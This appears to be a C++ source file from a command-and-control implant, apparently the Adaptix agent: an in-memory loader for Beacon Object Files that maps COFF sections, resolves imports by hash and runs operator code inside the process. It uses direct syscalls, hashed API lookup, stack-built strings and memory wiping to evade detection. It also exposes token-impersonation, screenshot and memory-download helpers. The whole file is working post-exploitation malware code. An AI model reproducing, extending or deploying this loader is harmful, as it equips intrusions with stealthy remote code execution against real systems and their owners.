#include "bof_loader.h"
#include "ProcLoader.h"
#include "Syscalls.h"
#include "utils.h"
#include "Boffer.h"

__declspec(thread) custom_jmp_buf g_bofJmpBuf;
__declspec(thread) volatile BOOL g_bofExecActive = FALSE;
__declspec(thread) volatile PVOID g_bofCodeBase = NULL;
__declspec(thread) volatile SIZE_T g_bofCodeSize = 0;

struct BofCleanupState {
	LPVOID* mapFunctions;
	PVOID   singleBase;
	SIZE_T  singleSize;
	PCHAR   entryFuncName;
};
__declspec(thread) volatile BofCleanupState g_bofCleanup = {};

#define llabs(n) ((n) < 0 ? -(n) : (n))

#if defined(__x86_64__) || defined(_WIN64)
int IMP_LENGTH = 6;
#else
int IMP_LENGTH = 7;
#endif

int my_strncpy_s(char* dest, unsigned int destsz, const char* src, unsigned int count) {
	if (!dest || !src) return 1;
	if (destsz == 0)   return 2;

	unsigned int i = 0;
	for (; i < count && i < destsz - 1 && src[i] != '\0'; ++i)
		dest[i] = src[i];

	if (i < count && src[i] != '\0') {
		dest[0] = '\0';
		return 3;
	}
	dest[i] = '\0';
	return 0;
}

void InitBofOutputData()
{
	if (bofOutputPacker == NULL)
		bofOutputPacker = new Packer();
}

#define BEACON_FUNCTIONS_COUNT 32

BOF_API BeaconFunctions[BEACON_FUNCTIONS_COUNT] = {

	/// 5 - Data Parser API

	{ HASH_FUNC_BEACONDATAPARSE,              (LPVOID) BeaconDataParse },
	{ HASH_FUNC_BEACONDATAINT,                (LPVOID) BeaconDataInt },
	{ HASH_FUNC_BEACONDATASHORT,              (LPVOID) BeaconDataShort },
	{ HASH_FUNC_BEACONDATALENGTH,             (LPVOID) BeaconDataLength },
	{ HASH_FUNC_BEACONDATAEXTRACT,            (LPVOID) BeaconDataExtract },

	/// 2 - Output API

	{ HASH_FUNC_BEACONOUTPUT,                 (LPVOID) BeaconOutput },
	{ HASH_FUNC_BEACONPRINTF,                 (LPVOID) BeaconPrintf },

	/// 7 - Format API

	{ HASH_FUNC_BEACONFORMATALLOC,            (LPVOID) BeaconFormatAlloc },
	{ HASH_FUNC_BEACONFORMATRESET,            (LPVOID) BeaconFormatReset },
	{ HASH_FUNC_BEACONFORMATAPPEND,           (LPVOID) BeaconFormatAppend },
	{ HASH_FUNC_BEACONFORMATPRINTF,           (LPVOID) BeaconFormatPrintf },
	{ HASH_FUNC_BEACONFORMATTOSTRING,         (LPVOID) BeaconFormatToString },
	{ HASH_FUNC_BEACONFORMATFREE,             (LPVOID) BeaconFormatFree },
	{ HASH_FUNC_BEACONFORMATINT,              (LPVOID) BeaconFormatInt },

	/// 7 - Internal APIs

	{ HASH_FUNC_BEACONUSETOKEN,               (LPVOID) BeaconUseToken },
	{ HASH_FUNC_BEACONREVERTTOKEN,            (LPVOID) BeaconRevertToken },
	{ HASH_FUNC_BEACONISADMIN,                (LPVOID) BeaconIsAdmin },
	//{ HASH_FUNC_BEACONGETSPAWNTO,             BeaconGetSpawnTo },
	//{ HASH_FUNC_BEACONSPAWNTEMPORARYPROCESS,  BeaconSpawnTemporaryProcess },
	//{ HASH_FUNC_BEACONINJECTPROCESS,          BeaconInjectProcess },
	//{ HASH_FUNC_BEACONINJECTTEMPORARYPROCESS, BeaconInjectTemporaryProcess },
	//{ HASH_FUNC_BEACONCLEANUPPROCESS,         BeaconCleanupProcess },
	//{ HASH_FUNC_BEACONINFORMATION,            BeaconInformation },
	{ HASH_FUNC_TOWIDECHAR,					  (LPVOID) toWideChar },
	{ HASH_FUNC_BEACONADDVALUE,               (LPVOID) BeaconAddValue },
	{ HASH_FUNC_BEACONGETVALUE,               (LPVOID) BeaconGetValue },
	{ HASH_FUNC_BEACONREMOVEVALUE,            (LPVOID) BeaconRemoveValue },

	/// 2 - Adaptix APIs
	{ HASH_FUNC_AXADDSCREENSHOT,  (LPVOID) AxAddScreenshot },
	{ HASH_FUNC_AXDOWNLOADMEMORY, (LPVOID) AxDownloadMemory },

	/// 3 - Async BOF APIs
	{ HASH_FUNC_BEACONREGISTERTHREADCALLBACK,   (LPVOID) BeaconRegisterThreadCallback },
	{ HASH_FUNC_BEACONUNREGISTERTHREADCALLBACK, (LPVOID) BeaconUnregisterThreadCallback },
	{ HASH_FUNC_BEACONWAKEUP,                   (LPVOID) BeaconWakeup },
	{ HASH_FUNC_BEACONGETSTOPJOBEVENT,          (LPVOID) BeaconGetStopJobEvent },

	/// 5 - Other APIs

	{ HASH_FUNC_LOADLIBRARYA,                 (LPVOID) proxy_LoadLibraryA },
	{ HASH_FUNC_GETMODULEHANDLEA,             (LPVOID) proxy_GetModuleHandleA },
	{ HASH_FUNC_FREELIBRARY,                  (LPVOID) proxy_FreeLibrary },
	{ HASH_FUNC_GETPROCADDRESS,				  (LPVOID) proxy_GetProcAddress },
	{ HASH_FUNC___C_SPECIFIC_HANDLER,         NULL },
};

void* FindProcBySymbol(char* symbol)
{
	if ( StrLenA(symbol) > IMP_LENGTH) {
		ULONG funcHash = Djb2A((PUCHAR) symbol + IMP_LENGTH);
		for (int i = 0; i < BEACON_FUNCTIONS_COUNT; i++) {
			if (funcHash == BeaconFunctions[i].hash) {
				if ( BeaconFunctions[i].proc != NULL )
					return BeaconFunctions[i].proc;
			}
		}

		char symbolCopy[1024] = { 0 };
		memcpy(symbolCopy, symbol, StrLenA(symbol));

		CHAR c1[] = { '$',0 };
		CHAR c2[] = { '@',0 };

		char* moduleName = symbolCopy + IMP_LENGTH;
		moduleName = StrTokA(moduleName, c1);

		char* funcName = StrTokA(NULL, c1);
		funcName = StrTokA(funcName, c2);

		funcHash = Djb2A((PUCHAR)funcName);

		HMODULE hModule = NULL;
		{
			typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, PULONG, PUNICODE_STRING, PVOID*);
			static pLdrLoadDll fnLdr = NULL;
			if (!fnLdr) {
				HMODULE hNt = GetModuleAddress(HASH_LIB_NTDLL);
				if (hNt) fnLdr = (pLdrLoadDll)GetSymbolAddress(hNt, Djb2A((PUCHAR)"LdrLoadDll"));
			}
			if (fnLdr) {
				WCHAR wMod[256] = {0};
				int k = 0;
				while (moduleName[k] && k < 255) { wMod[k] = (WCHAR)moduleName[k]; k++; }
				UNICODE_STRING uStr;
				uStr.Length = (USHORT)(k * sizeof(WCHAR));
				uStr.MaximumLength = (USHORT)((k + 1) * sizeof(WCHAR));
				uStr.Buffer = wMod;
				fnLdr(NULL, NULL, &uStr, (PVOID*)&hModule);
			}
			if (!hModule) hModule = ApiWin->LoadLibraryA(moduleName);
		}

		memset(symbolCopy, 0, StrLenA(symbol));

		if (hModule)
			return GetSymbolAddress(hModule, funcHash);
	}

	return NULL;
}

char* PrepareEntryName(char* targetFuncName)
{
#if defined(__x86_64__) || defined(_WIN64)
	return targetFuncName;
#else
	int targetLength = StrLenA(targetFuncName);
	char* entryName = (char*)MemAllocLocal(targetLength + 2);
	if (!entryName)
		return NULL;

	entryName[0] = '_';
	memcpy(entryName + 1, targetFuncName, targetLength + 1);
	return entryName;
#endif
}

void FreeFunctionName(char* targetFuncName)
{
#if !defined(__x86_64__) && !defined(_WIN64)
	MemFreeLocal((LPVOID*) & targetFuncName, StrLenA(targetFuncName));
#endif
}

bool AllocateSections(unsigned char* coffFile, COF_HEADER* pHeader, PCHAR* mapSections, PVOID* outBase, SIZE_T* outSize)
{
	SIZE_T totalSize = 0;
	SIZE_T offsets[MAX_SECTIONS] = { 0 };

	for (int i = 0; i < pHeader->NumberOfSections; i++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * i));
		if (pSection->SizeOfRawData == 0) continue;
		offsets[i] = totalSize;
		totalSize += (pSection->SizeOfRawData + 0xFFF) & ~0xFFF;
	}

	if (totalSize == 0) {
		*outBase = NULL;
		*outSize = 0;
		return TRUE;
	}

	PVOID baseAddr = NULL;
	NTSTATUS status = Sys_NtAllocateVirtualMemory(
		(HANDLE)-1, &baseAddr, 0, &totalSize,
		MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	if (!NT_SUCCESS(status))
		baseAddr = ApiWin->VirtualAlloc(NULL, totalSize,
			MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	if (!baseAddr) return FALSE;

	*outBase = baseAddr;
	*outSize = totalSize;

	for (int i = 0; i < pHeader->NumberOfSections; i++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * i));
		if (pSection->SizeOfRawData == 0) {
			mapSections[i] = NULL;
			continue;
		}
		mapSections[i] = (char*)baseAddr + offsets[i];

		if (pSection->PointerToRawData)
			memcpy(mapSections[i], coffFile + pSection->PointerToRawData, pSection->SizeOfRawData);
		else
			memset(mapSections[i], 0, pSection->SizeOfRawData);
	}
	return TRUE;
}

bool ProtectSections(unsigned char* coffFile, COF_HEADER* pHeader, PCHAR* mapSections)
{
	for (int i = 0; i < pHeader->NumberOfSections; i++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * i));
		if (!mapSections[i] || pSection->SizeOfRawData == 0)
			continue;

		if (pSection->Characteristics & IMAGE_SCN_MEM_EXECUTE) {
			PVOID baseAddr = mapSections[i];
			SIZE_T regionSize = pSection->SizeOfRawData;
			ULONG oldProtect = 0;

			NTSTATUS status = Sys_NtProtectVirtualMemory(
				(HANDLE)-1, &baseAddr, &regionSize,
				PAGE_EXECUTE_READ, &oldProtect);

			if (!NT_SUCCESS(status) && ApiWin->VirtualProtect) {
				DWORD dwOld = 0;
				ApiWin->VirtualProtect(mapSections[i], pSection->SizeOfRawData,
					PAGE_EXECUTE_READ, &dwOld);
			}
		}
	}
	return TRUE;
}

void CleanupSections(PVOID singleBase, SIZE_T singleSize, PCHAR* mapSections, int maxSections)
{
	for (int i = 0; i < maxSections; i++)
		mapSections[i] = NULL;

	if (singleBase) {
		PVOID baseAddr = singleBase;
		SIZE_T regionSize = 0;
		Sys_NtFreeVirtualMemory((HANDLE)-1, &baseAddr, &regionSize, MEM_RELEASE);
	}
}

static void CleanupSectionsZero(unsigned char* coffFile, COF_HEADER* pHeader, PVOID singleBase, SIZE_T singleSize, PCHAR* mapSections, int maxSections)
{
	if (singleBase && singleSize) {
		PVOID base = singleBase;
		SIZE_T sz = singleSize;
		ULONG old = 0;
		NTSTATUS status = Sys_NtProtectVirtualMemory((HANDLE)-1, &base, &sz, PAGE_READWRITE, &old);
		if (!NT_SUCCESS(status) && ApiWin->VirtualProtect) {
			DWORD dwOld = 0;
			ApiWin->VirtualProtect(singleBase, singleSize, PAGE_READWRITE, &dwOld);
		}
		memset(singleBase, 0, singleSize);

		base = singleBase;
		sz = 0;
		Sys_NtFreeVirtualMemory((HANDLE)-1, &base, &sz, MEM_RELEASE);
	}

	for (int i = 0; i < maxSections; i++)
		mapSections[i] = NULL;
}

bool ProcessRelocations(unsigned char* coffFile, COF_HEADER* pHeader, PCHAR* mapSections, COF_SYMBOL* pSymbolTable, LPVOID* mapFunctions)
{
	bool status = TRUE;
	int mapFunctionsSize = 0;
	char* procSymbol = NULL;
	char  procSymbolShort[9] = { 0 };

	for (int sectionIndex = 0; sectionIndex < pHeader->NumberOfSections; sectionIndex++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * sectionIndex));
		COF_RELOCATION* pRelocTable = (COF_RELOCATION*)(coffFile + pSection->PointerToRelocations);

		for (int relocIndex = 0; relocIndex < pSection->NumberOfRelocations; relocIndex++) {
			COF_SYMBOL pSymbol = pSymbolTable[pRelocTable->SymbolTableIndex];
			if (pRelocTable->SymbolTableIndex >= pHeader->NumberOfSymbols) {
				BeaconOutput(BOF_ERROR_PARSE, NULL, 0);
				return FALSE;
			}

			int offset = 0;
			void* procAddress = NULL;
#ifdef _WIN64
			unsigned long long bigOffset = 0;
#endif

			if (pSymbol.Name.dwName[0] == 0) {
				procSymbol = ((char*)(pSymbolTable + pHeader->NumberOfSymbols)) + pSymbol.Name.dwName[1];
			}
			else {
				if (pSymbol.Name.cName[7] != 0) {
					my_strncpy_s(procSymbolShort, sizeof(procSymbolShort), pSymbol.Name.cName, sizeof(pSymbol.Name.cName));
					procSymbol = procSymbolShort;
				}
				else {
					procSymbol = pSymbol.Name.cName;
				}
			}

			if (pSymbol.SectionNumber > 0)  {
				procAddress = mapSections[pSymbol.SectionNumber - 1];
				procAddress = (void*)((char*)procAddress + pSymbol.Value);
			}
			else if(pSymbol.Value == 0 && (pSymbol.StorageClass == IMAGE_SYM_CLASS_EXTERNAL || pSymbol.StorageClass == IMAGE_SYM_CLASS_EXTERNAL_DEF)) {
				procAddress = FindProcBySymbol(procSymbol);
				if (procAddress == NULL && pSymbolTable[pRelocTable->SymbolTableIndex].SectionNumber == 0) {
					BeaconOutput(BOF_ERROR_SYMBOL, procSymbol, StrLenA(procSymbol));
					status = FALSE;
				}
				else {
					mapFunctions[mapFunctionsSize] = procAddress;
					procAddress = &mapFunctions[mapFunctionsSize];
					mapFunctionsSize++;
				}
			}
			else  {
				BeaconOutput(BOF_ERROR_SYMBOL, "Undefined symbol", 17);
				status = FALSE;
			}

			if (status != FALSE) {
#ifdef _WIN64
				if (pRelocTable->Type == IMAGE_REL_AMD64_ADDR64)
				{
					memcpy(&bigOffset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(unsigned long long));
					bigOffset += (unsigned long long) procAddress;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &bigOffset, sizeof(unsigned long long));
				}
				else if (pRelocTable->Type == IMAGE_REL_AMD64_ADDR32NB)
				{
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					if (((char*)(mapSections[pSymbol.SectionNumber - 1] + offset) - (char*)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4)) > 0xffffffff) {
						return FALSE;
					}
					offset = ((char*)(mapSections[pSymbol.SectionNumber - 1] + offset) - (char*)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4));
					offset += pSymbolTable[pRelocTable->SymbolTableIndex].Value;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(int));
				}
				else if (pRelocTable->Type == IMAGE_REL_AMD64_REL32 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_1 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_2 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_3 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_4 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_5)
				{
					offset = 0;
					int typeIndex = pRelocTable->Type - 4;

					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					if (llabs((long long)procAddress - (long long)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4 + typeIndex)) > UINT_MAX) {
						return FALSE;
					}
					offset += ((size_t)procAddress - ((size_t)mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4 + typeIndex));
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(int));
				}
#else
				if (pRelocTable->Type == IMAGE_REL_I386_DIR32)
				{
					offset = 0;
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					offset = (unsigned int)procAddress + offset;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(unsigned int));
				}
				else if (pRelocTable->Type == IMAGE_REL_I386_REL32)
				{
					offset = 0;
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					offset = (unsigned int)procAddress - (unsigned int)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4);
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(unsigned int));
				}
#endif
			}
			pRelocTable = (COF_RELOCATION*)((char*)pRelocTable + sizeof(COF_RELOCATION));
		}
	}
	return status;
}

void ExecuteProc(char* entryFuncName, unsigned char* args, int argsSize, COF_SYMBOL* pSymbolTable, COF_HEADER* pHeader, PCHAR* mapSections)
{
	for (int i = 0; i < pHeader->NumberOfSymbols; i++) {
		if (StrCmpA(pSymbolTable[i].Name.cName, entryFuncName) == 0) {
			void(*proc)(char*, unsigned long) = (void(*)(char*, unsigned long)) (mapSections[pSymbolTable[i].SectionNumber - 1] + pSymbolTable[i].Value);
			proc((char*)args, argsSize);
			return;
		}
	}
	BeaconOutput(BOF_ERROR_ENTRY, NULL, 0);
}

Packer* ObjectExecute(ULONG taskId, char* targetFuncName, unsigned char* coffFile, unsigned int cofFileSize, unsigned char* args, int argsSize)
{
	COF_HEADER* pHeader      = NULL;
	COF_SYMBOL* pSymbolTable = NULL;
	PCHAR entryFuncName      = NULL;
	LPVOID* mapFunctions     = NULL;
	BOOL  result             = FALSE;
	PCHAR mapSections[MAX_SECTIONS] = { 0 };
	PVOID singleBase         = NULL;
	SIZE_T singleSize        = 0;
	PVOID mapFuncBase        = NULL;
	SIZE_T mapFuncSize       = MAP_FUNCTIONS_SIZE;
	NTSTATUS ntStatus        = 0;
	int bofCrash             = 0;

	InitBofOutputData();
	bofTaskId = taskId;

	if (!coffFile || !targetFuncName) {
		goto RET;
	}

	pHeader = (COF_HEADER*)coffFile;
	pSymbolTable = (COF_SYMBOL*)(coffFile + pHeader->PointerToSymbolTable);

	entryFuncName = PrepareEntryName(targetFuncName);
	if (!entryFuncName) {
		BeaconOutput(BOF_ERROR_ENTRY, NULL, 0);
		goto RET;
	}

	result = AllocateSections(coffFile, pHeader, mapSections, &singleBase, &singleSize);
	if (!result) {
		BeaconOutput(BOF_ERROR_ALLOC, NULL, 0);
		goto RET;
	}

	g_bofCleanup.singleBase = singleBase;
	g_bofCleanup.singleSize = singleSize;

	ntStatus = Sys_NtAllocateVirtualMemory(
		(HANDLE)-1, &mapFuncBase, 0, &mapFuncSize,
		MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!NT_SUCCESS(ntStatus))
		mapFuncBase = ApiWin->VirtualAlloc(NULL, MAP_FUNCTIONS_SIZE,
			MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	mapFunctions = (LPVOID*)mapFuncBase;
	if (!mapFunctions) {
		BeaconOutput(BOF_ERROR_ALLOC, NULL, 0);
		goto RET;
	}

	g_bofCleanup.mapFunctions = mapFunctions;
	g_bofCleanup.entryFuncName = entryFuncName;

	result = ProcessRelocations(coffFile, pHeader, mapSections, pSymbolTable, mapFunctions);
	if (!result) {
		goto RET;
	}

	ProtectSections(coffFile, pHeader, mapSections);

	if (ApiNt->NtFlushInstructionCache)
		ApiNt->NtFlushInstructionCache((HANDLE)-1, NULL, 0);

	g_bofCodeBase = singleBase;
	g_bofCodeSize = singleSize;
	g_bofExecActive = TRUE;
	bofCrash = custom_setjmp(g_bofJmpBuf);
	if (bofCrash == 0) {
		ExecuteProc(entryFuncName, args, argsSize, pSymbolTable, pHeader, mapSections);
	} else {
		char cm[32];
		cm[0]='C'; cm[1]='O'; cm[2]='F'; cm[3]='F'; cm[4]=' ';
		cm[5]='f'; cm[6]='a'; cm[7]='u'; cm[8]='l'; cm[9]='t';
		cm[10]=' '; cm[11]='0'; cm[12]='x';
		int p = 13;
		ULONG code = (ULONG)bofCrash;
		for (int i = 7; i >= 0; i--) {
			int nib = (code >> (i * 4)) & 0xF;
			cm[p++] = (char)(nib < 10 ? '0' + nib : 'A' + nib - 10);
		}
		cm[p] = 0;
		BeaconOutput(BOF_ERROR_PARSE, cm, p);
	}
	g_bofExecActive = FALSE;
	g_bofCodeBase = NULL;
	g_bofCodeSize = 0;

RET:
	if (g_bofCleanup.mapFunctions) {
		PVOID mfBase = (PVOID)g_bofCleanup.mapFunctions;
		SIZE_T mfSize = MAP_FUNCTIONS_SIZE;
		ULONG mfOld = 0;
		NTSTATUS mfStatus = Sys_NtProtectVirtualMemory((HANDLE)-1, &mfBase, &mfSize, PAGE_READWRITE, &mfOld);
		if (!NT_SUCCESS(mfStatus) && ApiWin->VirtualProtect) {
			DWORD dwOld = 0;
			ApiWin->VirtualProtect(g_bofCleanup.mapFunctions, MAP_FUNCTIONS_SIZE, PAGE_READWRITE, &dwOld);
		}
		memset((void*)g_bofCleanup.mapFunctions, 0, MAP_FUNCTIONS_SIZE);
		mfBase = (PVOID)g_bofCleanup.mapFunctions;
		mfSize = 0;
		Sys_NtFreeVirtualMemory((HANDLE)-1, &mfBase, &mfSize, MEM_RELEASE);
		g_bofCleanup.mapFunctions = NULL;
	}

	FreeFunctionName((PCHAR)g_bofCleanup.entryFuncName);
	CleanupSectionsZero(coffFile, pHeader, (PVOID)g_bofCleanup.singleBase, (SIZE_T)g_bofCleanup.singleSize, mapSections, MAX_SECTIONS);
	g_bofCleanup.singleBase = NULL;
	g_bofCleanup.singleSize = 0;
	g_bofCleanup.entryFuncName = NULL;

	bofTaskId = 0;

	return bofOutputPacker;
}
